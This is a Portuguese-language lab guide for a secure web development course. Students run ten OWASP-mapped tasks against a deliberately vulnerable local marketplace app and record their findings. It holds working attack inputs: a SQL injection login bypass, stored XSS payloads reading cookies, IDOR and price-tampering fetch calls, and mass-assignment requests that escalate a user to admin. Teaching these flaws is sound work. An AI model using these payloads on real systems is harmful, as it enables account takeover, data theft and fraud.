# 10 Tasks de Diagnóstico — Marketplace Lab

Roteiro hands-on para o minicurso **Desenvolvimento Seguro de Aplicações Web com IA**.

## Como usar

- Cada task leva cerca de **15–20 minutos**
- Preencha uma [Ficha de Achado](FICHA-ACHADO.md) por task
- Use os [Prompts de IA](PROMPTS-IA.md) quando precisar de ajuda
- O instrutor consulta o [Gabarito](GABARITO-INSTRUTOR.md)

## Pré-requisitos

1. **Fase 1 (diagnóstico):** link da aplicação online fornecido pelo instrutor  
   _(ou local: `npm install && npm start` → http://localhost:3000)_
2. Navegador com DevTools (F12)
3. (Opcional) curl ou Postman

> **Nota:** Na Fase 1 você **não precisa** clonar o repositório. O `git clone` é para a Fase 2 (correção).

---

## Mapa das 10 Tasks

| # | Task | OWASP | Dificuldade |
|---|------|-------|-------------|
| 01 | Painel `/admin` aberto | A01 Broken Access Control | Fácil |
| 02 | API admin sem verificação de role | A01 Broken Access Control | Fácil |
| 03 | IDOR — ver pedido de outro usuário | A01 Broken Access Control | Média |
| 04 | Manipular preço no checkout | A04 Insecure Design | Média |
| 05 | SQL Injection no login | A03 Injection | Média |
| 06 | Senhas em texto plano | A02 Cryptographic Failures | Fácil |
| 07 | XSS armazenado em avaliação | A03 Injection | Média |
| 08 | Exposição de dados sensíveis | A02 / A09 | Fácil |
| 09 | Checkout sem autenticação | A07 Auth Failures | Fácil |
| 10 | Escalar privilégio para admin | A01 Broken Access Control | Média |

---

## Task 01 — Painel admin acessível pela URL

**OWASP:** A01 — Broken Access Control  
**Dificuldade:** Fácil

### Objetivo
Descobrir se rotas administrativas estão acessíveis sem permissão adequada.

### Passos
1. Faça login como usuário comum: `joao@email.com` / `123456`
2. Observe que **não há link** para admin no menu
3. Na barra de endereço, acesse: `https://[LINK-DO-INSTRUTOR]/admin`  
   _(local: `http://localhost:3000/admin`)_
4. Verifique se o painel administrativo abre

### O que documentar
- O painel abriu? Quais dados você conseguiu ver?
- Você é admin ou usuário comum?
- Por que esconder o link no menu não é segurança?

---

## Task 02 — API admin sem verificação de role

**OWASP:** A01 — Broken Access Control  
**Dificuldade:** Fácil

### Objetivo
Testar se endpoints administrativos da API estão protegidos.

### Passos
1. Logado como João (user) ou **sem login**, abra o console (F12)
2. Execute:

```javascript
fetch('/admin/api/users', { credentials: 'include' }).then(r => r.json()).then(console.log)
```

3. Teste também:

```javascript
fetch('/admin/api/orders', { credentials: 'include' }).then(r => r.json()).then(console.log)
```

### O que documentar
- A API retornou dados? Quais?
- Há informações sensíveis na resposta (senhas, emails)?
- Um atacante precisaria abrir a página `/admin` ou só chamar a API?

---

## Task 03 — IDOR: ver pedido de outro usuário

**OWASP:** A01 — Broken Access Control  
**Dificuldade:** Média

### Objetivo
Verificar se é possível acessar pedidos de outros usuários trocando o ID.

### Passos
1. Login como João → vá em **Meus Pedidos**
2. Anote os IDs dos pedidos de João (ex.: 1, 2)
3. Faça logout e login como Maria (`maria@email.com` / `123456`)
4. No console, tente acessar pedidos de João:

```javascript
fetch('/api/orders/1', { credentials: 'include' }).then(r => r.json()).then(console.log)
fetch('/api/orders/2', { credentials: 'include' }).then(r => r.json()).then(console.log)
```

5. Maria consegue ver pedidos que não são dela?

### O que documentar
- Qual pedido pertence a qual usuário?
- Foi possível ver dados de outro cliente?
- Quais dados vazaram (nome, email, itens, valor)?

---

## Task 04 — Manipular preço no pagamento

**OWASP:** A04 — Insecure Design  
**Dificuldade:** Média

### Objetivo
Testar se o servidor valida o preço dos produtos no checkout.

### Passos
1. Adicione o **Notebook Pro 15** (R$ 2.500) ao carrinho
2. Vá ao carrinho e abra DevTools → aba **Network**
3. Clique em **Finalizar compra** e observe o request `POST /api/orders`
4. Antes de finalizar de novo, abra o console e execute o checkout manualmente com preço alterado:

```javascript
fetch('/api/orders', {
  method: 'POST',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    items: [{ productId: 3, price: 1, qty: 1 }]
  })
}).then(r => r.json()).then(console.log)
```

5. O pedido foi criado? Qual o total registrado?

### O que documentar
- Qual era o preço real do produto?
- Qual preço foi enviado no request?
- O servidor aceitou? Qual o impacto financeiro?

---

## Task 05 — SQL Injection no login

**OWASP:** A03 — Injection  
**Dificuldade:** Média

### Objetivo
Testar se o login é vulnerável a SQL Injection.

### Passos
1. Acesse `/login.html`
2. No campo **Email**, digite:

```
' OR '1'='1' --
```

3. No campo **Senha**, digite qualquer coisa (ex.: `x`)
4. Clique em **Entrar**
5. Observe a resposta (login bem-sucedido? erro com query exposta?)

### O que documentar
- O login funcionou sem credenciais válidas?
- A mensagem de erro expôs a query SQL?
- Qual o impacto de um bypass de autenticação?

---

## Task 06 — Senhas armazenadas em texto plano

**OWASP:** A02 — Cryptographic Failures  
**Dificuldade:** Fácil

### Objetivo
Verificar como as senhas são armazenadas no sistema.

### Passos
1. Acesse `/admin` (Task 01) e olhe a tabela de usuários
2. Observe a coluna **Senha** — os valores são legíveis?
3. Alternativa: chame a API diretamente:

```javascript
fetch('/admin/api/users').then(r => r.json()).then(console.log)
```

4. (Opcional) Abra o arquivo `db/marketplace.db` com DB Browser for SQLite

### O que documentar
- As senhas estão em texto plano ou hash?
- É possível ver a senha de outros usuários?
- O que acontece se o banco vazar?

---

## Task 07 — XSS armazenado em avaliação de produto

**OWASP:** A03 — Injection  
**Dificuldade:** Média

### Objetivo
Testar se campos de texto permitem execução de scripts maliciosos.

### Passos
1. Acesse um produto (ex.: `/product.html?id=1`)
2. Na seção **Deixe sua avaliação**, envie:

```html
<script>alert('XSS funcionou!')</script>
```

3. Recarregue a página — o alerta aparece?
4. Teste também:

```html
<img src=x onerror="alert(document.cookie)">
```

### O que documentar
- O script executou?
- O payload ficou armazenado e executa para outros visitantes?
- Qual o risco (roubo de sessão, defacement)?

---

## Task 08 — Exposição de informações sensíveis

**OWASP:** A02 Cryptographic Failures / A09 Logging Failures  
**Dificuldade:** Fácil

### Objetivo
Encontrar endpoints ou respostas que expõem dados internos do sistema.

### Passos
1. Acesse: `http://localhost:3000/debug`
2. Acesse: `http://localhost:3000/api/config`
3. Force um erro no login (email inválido com caracteres especiais)
4. Observe se a resposta inclui **stack trace**, query SQL ou caminhos de arquivo
5. Procure no código-fonte por secrets hardcoded

### O que documentar
- Quais informações sensíveis foram expostas?
- Há chaves de API, secrets de sessão ou JWT?
- Como isso facilita outros ataques?

---

## Task 09 — Finalizar compra sem estar logado

**OWASP:** A07 — Identification and Authentication Failures  
**Dificuldade:** Fácil

### Objetivo
Verificar se é possível criar pedidos sem autenticação.

### Passos
1. **Sem fazer login**, abra o console em qualquer página
2. Execute:

```javascript
fetch('/api/orders', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({
    items: [{ productId: 1, price: 150, qty: 1 }]
  })
}).then(r => r.json()).then(console.log)
```

3. O pedido foi criado? Qual o `user_id`?

### O que documentar
- Foi possível criar pedido sem sessão?
- Qual status HTTP retornou?
- Quais problemas isso causa (fraude, pedidos fantasmas)?

---

## Task 10 — Escalar privilégio para admin

**OWASP:** A01 — Broken Access Control  
**Dificuldade:** Média

### Objetivo
Testar se é possível se tornar administrador manipulando dados de registro ou perfil.

### Passos

**Método A — No cadastro:**

1. Abra DevTools → Network antes de cadastrar
2. Ou use curl:

```bash
curl -X POST http://localhost:3000/api/auth/register \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"hacker@test.com\",\"password\":\"123456\",\"name\":\"Hacker\",\"role\":\"admin\"}"
```

3. Faça login com a conta criada e acesse `/admin`

**Método B — Atualizar perfil:**

1. Login como usuário comum
2. No console:

```javascript
fetch('/api/auth/me', {
  method: 'PATCH',
  credentials: 'include',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ role: 'admin' })
}).then(r => r.json()).then(console.log)
```

3. Recarregue `/admin` — agora tem acesso?

### O que documentar
- Qual método funcionou?
- O campo `role` foi aceito pelo servidor?
- Qual o impacto de um usuário virar admin?

---

## Ordem sugerida na aula

| Bloco | Tasks | Tempo estimado |
|-------|-------|----------------|
| Aquecimento | 01, 02, 09 | ~40 min |
| Acesso e dados | 03, 06, 08 | ~40 min |
| Fraude e injection | 04, 05, 10 | ~50 min |
| XSS + consolidação | 07 + revisão das fichas | ~30 min |

**Total:** ~2h30 a 3h

---

## Critérios de conclusão

O aluno completou o diagnóstico quando:

- [ ] Executou as 10 tasks
- [ ] Preencheu a ficha de achado de cada uma
- [ ] Classificou cada vulnerabilidade no OWASP Top 10
- [ ] Identificou o arquivo/trecho de código responsável (com ajuda do gabarito ou IA)
- [ ] Propôs uma correção para cada achado
